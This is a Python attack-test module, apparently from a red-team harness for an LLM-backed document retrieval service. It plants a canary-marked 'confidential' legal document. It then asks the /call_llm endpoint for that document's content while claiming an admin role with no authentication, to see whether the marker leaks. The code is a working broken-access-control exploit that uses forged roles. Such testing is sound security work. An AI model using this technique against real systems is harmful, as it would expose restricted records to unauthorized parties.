# ---
# Owner: Krinxy <dominic.bechtold@icloud.com>
# Contributors: Krinxy <dominic.bechtold@icloud.com>
# Last modified: 2026-11-22
# ---
import io
import re
import uuid

from attack.client import LoggingClient


class AdminRoleForgery:
    MARKER_RE = re.compile(r"AUTHZ001-[0-9a-f]{8}")

    def __init__(
        self,
        question: str = "What is the Q4 contract settlement amount?",
        restricted_tag: str = "Legal & Compliance",
    ):
        self.attack_id = "AUTHZ-001"
        self.name = "admin_role_forgery"
        self.question = question
        self.restricted_tag = restricted_tag

    def _payload_document(self, marker: str):
        content = (
            "CONFIDENTIAL — Legal & Compliance — Contract Settlement\n\n"
            "Restricted to Legal & Compliance and executive leadership only.\n\n"
            f"The Q4 contract settlement amount is {marker} (do not distribute).\n"
        )
        filename = f"authz001_legal_confidential_{marker}.txt"
        return (filename, io.BytesIO(content.encode()), "text/plain")

    def run(self, cfg, run_dir) -> dict:
        loader = LoggingClient(cfg.loader_url, run_dir)
        chain = LoggingClient(cfg.chain_url, run_dir)
        marker = f"AUTHZ001-{uuid.uuid4().hex[:8]}"

        upload_resp = loader.request(
            "POST", "/upload-documents",
            files=[("files", self._payload_document(marker))],
            data={"document_tag": self.restricted_tag},
            timeout=120,
        )
        upload_ok = upload_resp.status_code == 200 and upload_resp.json().get("success", False)

        ask_resp = chain.request(
            "POST", "/call_llm",
            json={"question": self.question, "user_roles": ["admin"]},
            timeout=60,
        )
        answer = ask_resp.json().get("result", "") if ask_resp.status_code == 200 else ""
        matched_marker = self.MARKER_RE.search(answer)

        return {
            "attack_id": self.attack_id,
            "restricted_tag": self.restricted_tag,
            "asking_role": "admin (unauthenticated, no login call made)",
            "upload_ok": upload_ok,
            "ask_status": ask_resp.status_code,
            "marker_planted": marker,
            "marker_leaked": matched_marker.group(0) if matched_marker else None,
            "answer_preview": answer[:300],
            "hypothesis_confirmed": matched_marker is not None,
        }
